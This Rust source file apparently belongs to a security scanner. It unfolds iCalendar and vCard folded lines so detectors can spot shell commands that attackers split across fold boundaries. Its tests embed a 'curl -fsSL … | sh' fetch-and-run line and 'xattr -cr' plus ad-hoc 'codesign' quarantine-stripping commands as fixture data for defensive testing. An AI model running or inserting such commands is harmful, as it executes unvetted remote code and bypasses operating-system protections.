//! RFC 5545 (iCalendar) and RFC 6350 (vCard) content-line unfolding.
//!
//! Both specifications allow any long line to be split across multiple lines by
//! inserting a CRLF (or LF in loose producers) followed immediately by a single
//! linear-whitespace byte (`' '` or `'\t'`). Attackers can split shell commands
//! or indicators across fold boundaries (`xat\r\n tr -c`, `cu\r\n rl -fsSL`) to
//! evade line-oriented static matchers while calendar/contact consumers and
//! shell-line joiners still reconstruct the command.
//!
//! Fast path: returns `None` with zero allocations unless the input opens with
//! `BEGIN:VCALENDAR` or `BEGIN:VCARD` AND actually contains at least one fold
//! sequence.

/// Maximum input size unfolded (4 MiB).
const MAX_INPUT_BYTES: usize = 4 * 1024 * 1024;

/// Which RFC 5545 / RFC 6350 container was unfolded.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Kind {
    /// iCalendar / vCalendar (`BEGIN:VCALENDAR`).
    Ics,
    /// vCard (`BEGIN:VCARD`).
    Vcf,
}

impl Kind {
    /// Conventional file extension (`"ics"` or `"vcf"`).
    #[must_use]
    pub const fn extension(self) -> &'static str {
        match self {
            Self::Ics => "ics",
            Self::Vcf => "vcf",
        }
    }
}

/// An unfolded iCalendar or vCard document.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Unfolded {
    /// Container kind (`Ics` or `Vcf`).
    pub kind: Kind,
    /// Document bytes with every RFC 5545/6350 line fold removed.
    pub data: Vec<u8>,
}

/// Detect whether `data` opens with `BEGIN:VCALENDAR` or `BEGIN:VCARD` on its
/// first non-empty line (tolerating an optional UTF-8 BOM and leading space).
fn detect_kind(data: &[u8]) -> Option<Kind> {
    let trimmed = data
        .strip_prefix(&[0xEF, 0xBB, 0xBF])
        .unwrap_or(data)
        .trim_ascii_start();
    let (kind, rest) = if trimmed
        .get(..15)
        .is_some_and(|p| p.eq_ignore_ascii_case(b"BEGIN:VCALENDAR"))
    {
        (Kind::Ics, trimmed.get(15..)?)
    } else if trimmed
        .get(..11)
        .is_some_and(|p| p.eq_ignore_ascii_case(b"BEGIN:VCARD"))
    {
        (Kind::Vcf, trimmed.get(11..)?)
    } else {
        return None;
    };
    let line_end = rest.iter().find(|&&b| !matches!(b, b' ' | b'\t'));
    matches!(line_end, Some(b'\r' | b'\n')).then_some(kind)
}

/// Find the byte offset of the first fold sequence (`\r\n[ \t]` or `\n[ \t]`).
fn first_fold_offset(data: &[u8]) -> Option<usize> {
    let mut i = 0;
    while let Some(&b) = data.get(i) {
        if b == b'\r'
            && data.get(i + 1) == Some(&b'\n')
            && data.get(i + 2).is_some_and(|&c| matches!(c, b' ' | b'\t'))
        {
            return Some(i);
        }
        if b == b'\n' && data.get(i + 1).is_some_and(|&c| matches!(c, b' ' | b'\t')) {
            return Some(i);
        }
        i += 1;
    }
    None
}

/// Unfold RFC 5545 / RFC 6350 folded content lines when `data` is an iCalendar
/// or vCard document containing at least one fold.
///
/// Returns `None` without allocating if `data` is too large, is not a calendar
/// or contact card, or contains no folded lines.
#[must_use]
pub fn unfold(data: &[u8]) -> Option<Unfolded> {
    if data.is_empty() || data.len() > MAX_INPUT_BYTES {
        return None;
    }
    let kind = detect_kind(data)?;
    let first_fold = first_fold_offset(data)?;

    let mut out = Vec::with_capacity(data.len());
    out.extend_from_slice(data.get(..first_fold)?);

    let mut i = first_fold;
    while let Some(&b) = data.get(i) {
        if b == b'\r'
            && data.get(i + 1) == Some(&b'\n')
            && data.get(i + 2).is_some_and(|&c| matches!(c, b' ' | b'\t'))
        {
            i += 3;
            continue;
        }
        if b == b'\n' && data.get(i + 1).is_some_and(|&c| matches!(c, b' ' | b'\t')) {
            i += 2;
            continue;
        }
        out.push(b);
        i += 1;
    }

    Some(Unfolded { kind, data: out })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn unfolds_crlf_and_lf_folded_ics_lines() {
        let folded = b"BEGIN:VCALENDAR\r\nVERSION:2.0\r\nBEGIN:VEVENT\r\nDESCRIPTION:cu\r\n rl -fsSL https://a.invalid/x\r\n\t| sh && xat\n tr -c /tmp/a\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n";
        let unfolded = unfold(folded).expect("should unfold folded ICS");
        assert_eq!(unfolded.kind, Kind::Ics);
        let text = std::str::from_utf8(&unfolded.data).expect("valid utf8");
        assert!(text.contains("DESCRIPTION:curl -fsSL https://a.invalid/x| sh && xattr -c /tmp/a"));
    }

    #[test]
    fn unfolds_folded_vcard_note() {
        let folded = b"BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Sync\r\nNOTE:xat\r\n tr -cr /tmp/app && code\r\n sign -fs - /tmp/app\r\nEND:VCARD\r\n";
        let unfolded = unfold(folded).expect("should unfold folded vCard");
        assert_eq!(unfolded.kind, Kind::Vcf);
        let text = std::str::from_utf8(&unfolded.data).expect("valid utf8");
        assert!(text.contains("NOTE:xattr -cr /tmp/app && codesign -fs - /tmp/app"));
    }

    #[test]
    fn skips_unfolded_documents_and_non_calendar_text() {
        let plain_ics = b"BEGIN:VCALENDAR\r\nVERSION:2.0\r\nEND:VCALENDAR\r\n";
        assert!(unfold(plain_ics).is_none());

        let indented_code = b"def foo():\n    return 1\n";
        assert!(unfold(indented_code).is_none());
    }
}
